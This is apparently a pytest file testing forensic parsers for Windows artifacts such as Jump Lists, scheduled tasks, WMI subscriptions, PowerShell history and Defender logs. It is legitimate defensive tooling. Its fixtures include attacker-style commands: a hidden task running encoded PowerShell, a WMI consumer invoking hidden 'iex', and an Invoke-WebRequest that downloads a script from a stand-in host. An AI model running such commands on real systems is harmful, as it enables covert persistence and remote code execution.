"""Windows artifacts read in Phase F (design spec 6.1.1): Jump Lists (and the compound file reader
under them), RecentFileCache, scheduled task XML, WMI subscriptions, the Recycle Bin, PowerShell
history, setupapi, WER, W3C and MPLog; and the parser that is told a file by its folder."""
import struct

import pytest

from casestrata.core import normalize
from casestrata.core.parsers import registry
from casestrata.core.parsers.cfb import CfbError, Compound
from casestrata.core.parsers.jumplist import JumpListParser
from casestrata.core.parsers.windows_more import (MpLogParser, PowerShellHistoryParser, RecentFileCacheParser,
                                                  RecycleBinParser, SetupApiParser, TaskXmlParser, W3cParser,
                                                  WerParser, WmiRepositoryParser)
import cfb_build as cb
import lnk_build as lb
from test_core_windows import issues, parsed, records

FT = 133_000_000_000_000_000


def destlist(entries: list[tuple[int, int, int, str]]) -> bytes:
    out = struct.pack("<II", 4, len(entries)) + b"\x00" * 24
    for number, used, uses, path in entries:
        body = bytearray(0x82)
        body[0x48:0x48 + 4] = b"ws01"
        struct.pack_into("<I", body, 0x58, number)
        struct.pack_into("<Q", body, 0x64, used)
        struct.pack_into("<i", body, 0x6C, -1)
        struct.pack_into("<I", body, 0x74, uses)
        struct.pack_into("<H", body, 0x80, len(path))
        out += bytes(body) + path.encode("utf-16-le") + b"\x00" * 4
    return out


def test_a_compound_file_reads_small_and_large_streams_and_refuses_a_loop():
    big = bytes(range(256)) * 40
    data = cb.compound([("1", b"small one"), ("DestList", big)])
    found = Compound(data)
    names = {e.name: found.read(e) for e in found.streams()}
    assert names == {"1": b"small one", "DestList": big}
    broken = bytearray(data)
    struct.pack_into("<I", broken, 512 + 4 * 2, 2)      # the directory's sector points at itself
    with pytest.raises(CfbError):
        Compound(bytes(broken))
    with pytest.raises(CfbError):
        Compound(b"not a compound file" * 40)


def test_an_automatic_jump_list_gives_a_link_per_entry_with_its_last_use():
    link = lb.lnk(target=r"C:\Users\bob\secret.docx", times=(FT, FT, FT))
    data = cb.compound([("DestList", destlist([(1, FT + 10, 4, r"C:\Users\bob\secret.docx")])), ("1", link)])
    found = parsed(JumpListParser(), data, "5f7b5f1e01b83767.automaticDestinations-ms")
    assert issues(found) == []
    (entry,) = records(found)
    f = entry.fields
    assert (f["target_path"], f["app_id"], f["entry"], f["last_used"], f["uses"], f["pinned"], f["host"]) == (
        r"C:\Users\bob\secret.docx", "5f7b5f1e01b83767", 1, FT + 10, 4, False, "ws01")
    assert entry.record_ref == "stream:1" and entry.raw == link
    got = normalize.default().apply(f, "jumplist")
    assert got.columns["file_path"] == r"C:\Users\bob\secret.docx"
    assert ("last_used", "last_seen") in [(t.field, t.kind) for t in got.times]


def test_a_custom_jump_list_is_links_one_after_another():
    data = b"\xab\xfb\xbf\xba" + lb.lnk(target=r"C:\a.exe") + b"\x00" * 3 + lb.lnk(target=r"C:\b.exe")
    found = records(parsed(JumpListParser(), data, "x.customDestinations-ms"))
    assert [(r.fields["target_path"], r.fields["position"]) for r in found] == [(r"C:\a.exe", 0), (r"C:\b.exe", 1)]


def test_recentfilecache_lists_its_programs_in_order():
    body = b"".join(struct.pack("<I", len(p)) + p.encode("utf-16-le") + b"\x00\x00"
                    for p in (r"c:\temp\evil.exe", r"c:\windows\notepad.exe"))
    found = records(parsed(RecentFileCacheParser(), b"\x00" * 20 + body, "RecentFileCache.bcf"))
    assert [(r.fields["path"], r.fields["position"]) for r in found] == [(r"c:\temp\evil.exe", 0), (r"c:\windows\notepad.exe", 1)]


TASK = """<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo><Date>2022-03-02T15:09:30</Date><Author>CORP\\bob</Author><URI>\\Updater</URI></RegistrationInfo>
  <Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger></Triggers>
  <Principals><Principal id="Author"><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal></Principals>
  <Settings><Hidden>true</Hidden></Settings>
  <Actions Context="Author"><Exec><Command>powershell.exe</Command><Arguments>-enc AAAA</Arguments></Exec></Actions>
</Task>"""


def test_a_scheduled_task_is_told_by_its_folder_and_read_with_its_command():
    data = b"\xff\xfe" + TASK.encode("utf-16-le")
    assert registry.choose(data[:4096], "Updater", lineage="root:k/C/Windows/System32/Tasks/Updater").parser.name == "task_xml"
    assert registry.choose(data[:4096], "Updater", lineage="root:k/C/Users/bob/Updater").parser.name != "task_xml"
    (task,) = records(parsed(TaskXmlParser(), data, "Windows/System32/Tasks/Updater"))
    f = task.fields
    assert (f["task"], f["registered"], f["author"], f["userid"], f["hidden"], f["command"], f["triggers"]) == (
        "\\Updater", "2022-03-02T15:09:30", "CORP\\bob", "S-1-5-18", "true", "powershell.exe -enc AAAA", ["LogonTrigger"])
    got = normalize.default().apply(f, "task_xml")
    assert got.columns["command_line"] == "powershell.exe -enc AAAA" and got.times[0].kind == "created"


def test_a_task_with_a_dtd_is_refused():
    data = ('<?xml version="1.0"?><!DOCTYPE Task [<!ENTITY a "x">]><Task>&a;</Task>').encode()
    found = parsed(TaskXmlParser(), data, "Tasks/x")
    assert records(found) == [] and issues(found) == [("dtd_refused", "degraded", 1)]


def test_wmi_subscriptions_are_found_by_class_and_said_to_be_carved():
    consumer = b"CommandLineEventConsumer\x00\x00EvilConsumer\x00\x00powershell.exe -nop -w hidden -c iex\x00"
    filt = "__EventFilter\x00EvilFilter\x00SELECT * FROM __InstanceModificationEvent WITHIN 60\x00".encode("utf-16-le")
    data = b"\x00" * 100 + consumer + b"\x00" * 5000 + filt + b"\x00" * 200
    found = parsed(WmiRepositoryParser(), data, "OBJECTS.DATA")
    assert ("partial_interpretation", "info", 0) in issues(found)
    kinds = {r.fields["kind"]: r.fields for r in records(found)}
    assert kinds["wmi_consumer"]["command"].startswith("powershell.exe -nop")
    assert kinds["wmi_consumer"]["name"] == "EvilConsumer"
    assert kinds["wmi_filter"]["query"].startswith("SELECT * FROM __InstanceModificationEvent")


@pytest.mark.parametrize("version", [1, 2])
def test_a_recycle_bin_info_file_says_what_was_deleted_and_when(version):
    path = r"C:\Users\bob\Documents\plan.docx"
    if version == 1:
        data = struct.pack("<QQQ", 1, 2048, FT) + path.encode("utf-16-le").ljust(520, b"\x00")
    else:
        data = struct.pack("<QQQI", 2, 2048, FT, len(path) + 1) + path.encode("utf-16-le") + b"\x00\x00"
    (record,) = records(parsed(RecycleBinParser(), data, "$IAB12CD.docx"))
    f = record.fields
    assert (f["path"], f["size"], f["deleted"], f["content_file"]) == (path, 2048, FT, "$RAB12CD.docx")


def test_powershell_history_commands_carry_the_user_from_the_path():
    data = b"whoami\nInvoke-WebRequest http://x/a.ps1 -OutFile a.ps1\n"
    found = list(PowerShellHistoryParser().parse(
        __import__("test_core_windows").src(data),
        __import__("casestrata.core.parsers", fromlist=["ParseContext"]).ParseContext(
            "root:k/C/Users/bob/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt",
            "ConsoleHost_history.txt", {})))
    assert [(r.fields["command"], r.fields["user"]) for r in records(found)] == [
        ("whoami", "bob"), ("Invoke-WebRequest http://x/a.ps1 -OutFile a.ps1", "bob")]


def test_setupapi_gives_each_device_install_with_its_start_time():
    data = (b">>>  [Device Install (Hardware initiated) - USBSTOR\\Disk&Ven_SanDisk&Prod_Cruzer\\4C53&0]\r\n"
            b">>>  Section start 2022/03/02 15:09:30.123\r\n     ump: Creating Install Process\r\n")
    found = [r.fields for r in records(parsed(SetupApiParser(), data, "setupapi.dev.log"))]
    install = next(f for f in found if f["kind"] == "device_install")
    assert (install["device"], install["started"]) == ("USBSTOR\\Disk&Ven_SanDisk&Prod_Cruzer\\4C53&0", "2022/03/02 15:09:30.123")
    assert "unparsed_line" not in [reason for reason, _, _ in issues(parsed(SetupApiParser(), data, "setupapi.dev.log"))]


def test_a_wer_report_names_the_program_and_when_it_failed():
    text = f"Version=1\r\nEventType=APPCRASH\r\nEventTime={FT}\r\nSig[0].Name=Application Name\r\nSig[0].Value=evil.exe\r\n" \
           "Sig[3].Name=Fault Module Name\r\nSig[3].Value=ntdll.dll\r\nAppName=evil.exe\r\nAppPath=C:\\Users\\bob\\evil.exe\r\n"
    (record,) = records(parsed(WerParser(), b"\xff\xfe" + text.encode("utf-16-le"), "Report.wer"))
    f = record.fields
    assert (f["event"], f["time"], f["app_name"], f["app_path"], f["module"]) == (
        "APPCRASH", FT, "evil.exe", "C:\\Users\\bob\\evil.exe", "ntdll.dll")


def test_w3c_lines_take_their_names_from_the_fields_header_and_utc_times():
    data = (b"#Software: Microsoft Internet Information Services 10.0\r\n#Version: 1.0\r\n"
            b"#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) sc-status\r\n"
            b"2022-03-02 15:09:30 10.0.0.5 POST /upload.aspx - 443 - 203.0.113.9 Mozilla/5.0+(X) 200\r\n")
    parser = W3cParser()
    assert parser.sniff(data, "u_ex220302.log") > 0
    (record,) = records(parsed(parser, data, "u_ex220302.log"))
    got = normalize.default().apply(record.fields, "w3c")
    assert (got.columns["src_ip"], got.attrs["url"], got.attrs["status"], got.attrs["user_agent"]) == (
        "203.0.113.9", "/upload.aspx", "200", "Mozilla/5.0 (X)")
    assert got.times[0].raw == "2022-03-02T15:09:30Z"


def test_mplog_keeps_the_lines_with_a_time():
    data = b"2022-03-02T15:09:30.123Z DETECTION Threat Name: Trojan:Win32/Evil file:C:\\Users\\bob\\evil.exe\r\nno time here\r\n"
    found = [r.fields for r in records(parsed(MpLogParser(), data, "MPLog-20220302.log"))]
    assert found[0]["threat"] == "Trojan:Win32/Evil" and found[0]["path"] == "C:\\Users\\bob\\evil.exe"
    assert found[1] == {"text": "no time here"}
